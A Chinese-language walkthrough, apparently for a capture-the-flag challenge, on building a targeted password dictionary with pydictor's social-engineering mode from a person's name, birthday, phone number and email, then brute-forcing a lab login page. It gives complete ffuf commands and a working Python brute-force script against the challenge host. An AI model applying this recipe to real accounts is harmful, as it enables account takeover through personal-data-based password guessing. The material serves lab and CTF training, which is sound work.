下面按“准备 → 填字段 → 生成 → 用字典爆破”的顺序说明，最后给出针对这道题可以直接复制的命令。

## 1. 准备 pydictor

pydictor 是 Python 脚本，需要 Python 3：

```bash
git clone https://github.com/LandGrey/pydictor.git
cd pydictor
python3 pydictor.py --help
```

Windows 下把 `python3` 换成 `python` 即可。

## 2. 进入 SEDB 交互界面

```bash
python3 pydictor.py --sedb
```

进入后提示符是：

```text
pydictor SEDB>>
```

常用命令：

| 命令 | 作用 |
|---|---|
| `help` | 查看帮助 |
| `set 字段 值` | 设置信息，可一次给多个值 |
| `show` | 查看已设置的信息 |
| `rm 字段` | 删除某个字段 |
| `level 1~5` | 变体级别，**数字越小变体越多**，1 最全 |
| `leet 0/1` | 是否开启 1337 变体（0 关闭） |
| `len 最小 最大` | 限制生成密码长度 |
| `head 前缀` / `tail 后缀` | 全局加前缀/后缀 |
| `output 目录` | 指定结果目录 |
| `run` | 开始生成 |
| `exit` / `quit` | 退出 |

## 3. SEDB 支持的个人信息字段

| 字段 | 含义 | 本题的值 |
|---|---|---|
| `cname` | 中文姓名，或姓名全拼 | `向问天` 或 `xiangwentian` |
| `ename` | 英文名/姓名全拼 | `xiangwentian` |
| `sname` | 姓名简拼（首字母） | `xwt` |
| `birth` | 生日，必须是 8 位数字 | `20030321` |
| `phone` | 手机号，11 位 | `13560833734` |
| `email` | 邮箱 | `8347898324@qq.com` |
| `nickname` | 昵称 | `tian` |
| `usedpwd` | 历史密码（可选） | 题目没给可不填 |
| `usedchar` | 常用字符（可选） | 可不填 |
| `otherdate` | 其他日期（可选） | 可填 `20030321` |
| `idcard` | 身份证号（可选） | 可不填 |
| `jobnum` | 工号（可选） | 可不填 |
| `postcode` | 邮编（可选） | 可不填 |
| `uphone` / `hphone` | 单位/家庭电话（可选） | 可不填 |

> `set` 会做格式校验：`birth` 必须是 8 位数字，`phone` 必须是 11 位数字，`email` 要符合邮箱格式。填错时不会写入。
>
> 同一个字段可以给多个值，例如：
> ```text
> set sname xwt XWT
> set birth 20030321 030321
> ```

## 4. 针对本题的生成命令

### 方式 A：交互式输入

```text
set cname xiangwentian
set ename xiangwentian
set sname xwt
set birth 20030321
set phone 13560833734
set email 8347898324@qq.com
set nickname tian
show
run
exit
```

`show` 用来确认字段都设置成功；`run` 开始生成。

### 方式 B：非交互式（推荐，方便重复）

Linux / macOS：

```bash
python3 pydictor.py --sedb <<'EOF'
set cname xiangwentian
set ename xiangwentian
set sname xwt
set birth 20030321
set phone 13560833734
set email 8347898324@qq.com
set nickname tian
run
exit
EOF
```

Windows PowerShell：

```powershell
@'
set cname xiangwentian
set ename xiangwentian
set sname xwt
set birth 20030321
set phone 13560833734
set email 8347898324@qq.com
set nickname tian
run
exit
'@ | python pydictor.py --sedb
```

或者先把命令写进 `sedb_cmds.txt`，再执行：

```powershell
Get-Content .\sedb_cmds.txt | python .\pydictor.py --sedb
```

## 5. 输出位置和结果

`run` 结束后会打印类似：

```text
[+] A total of : 7832 lines
[+] Store in   : .../pydictor/results/sedb_093532.txt
```

默认输出在 `results/sedb_<时分秒>.txt`，编码一般是 UTF-8。  
这份 7832 行的字典就是用本题信息、默认配置生成的完整结果，里面同时包含：

```text
tian1
qq.com2003.
```

这也是为什么两个不同实例会命中不同密码：字典是同一份，取的是不同行。

## 6. 想要“更完整”的字典怎么办

`run` 生成的“完整”是相对于**你填的字段 + level + leet** 而言的，不是无限组合。想更全可以：

```text
level 1
leet 1
set usedpwd 旧密码
set usedchar 常用字符
set otherdate 20030321
set idcard ...
run
```

说明：

- **`level 1`**：变体最多（大小写、重复、反转、首字母等全开）；`level 5` 只保留原始值。
- **`leet 1`**：额外生成 1337 变体，字典会明显变大。
- 多填 `usedpwd`、`usedchar`、`otherdate` 等字段，规则会继续扩展。
- 字段越多、level 越低、leet 打开，字典可能从几千行涨到几十万甚至上百万行，爆破时间也会变长。

如果字典太大，可以用 `len 6 16` 限制长度，或提高 level 减少变体。

## 7. 用生成的字典爆破

### 用 ffuf

```bash
ffuf -u http://10.22.108.112:35094/login.php \
  -X POST \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=admin&password=FUZZ" \
  -w results/sedb_093532.txt \
  -fr "用户名或密码错误"
```

`-fr` 会过滤掉所有包含“用户名或密码错误”的响应，剩下的就是命中项。

### 用 Python 脚本

```python
import urllib.request, urllib.parse

url = "http://10.22.108.112:35094/login.php"
err = "用户名或密码错误"

for line in open("results/sedb_093532.txt", encoding="utf-8"):
    pw = line.rstrip("\n")
    data = urllib.parse.urlencode({"username": "admin", "password": pw}).encode()
    req = urllib.request.Request(url, data=data, headers={"User-Agent": "Mozilla/5.0"})
    body = urllib.request.urlopen(req, timeout=10).read().decode("utf-8", "ignore")
    if err not in body:
        print("FOUND:", repr(pw))
        print(body)
        break
```

题目量级只有几千条，单线程也很快；如果字典到几十万条，再加线程池。

## 8. 常见问题

1. **`set birth` 没反应**  
   生日必须是 8 位纯数字，`2003-03-21`、`030321` 这种格式不行，要写 `20030321`。

2. **`set phone` 没反应**  
   手机号必须是 11 位数字。

3. **`run` 报错或没生成文件**  
   先 `show` 确认至少设置了一个字段；`results/` 目录要有写权限。

4. **中文姓名怎么填**  
   `cname` 可以填中文 `向问天`，也可以填拼音 `xiangwentian`。如果控制台编码有问题，建议先用拼音；需要中文组合时再单独用 UTF-8 环境生成。

5. **字典跑完没命中**  
   先确认用户名是不是 `admin`，再尝试：
   - 补 `usedpwd`、`usedchar`、`otherdate`
   - 打开 `leet 1`
   - 把 `sname` 换成 `xiangwt`、`xwentian` 等不同简拼写法
   - 确认目标页面的错误提示文字，过滤器不要写错

核心思路就是：**信息越全，字典越贴近目标；pydictor 负责把“人可能怎么组合”穷举出来，你负责把结果喂给登录接口。**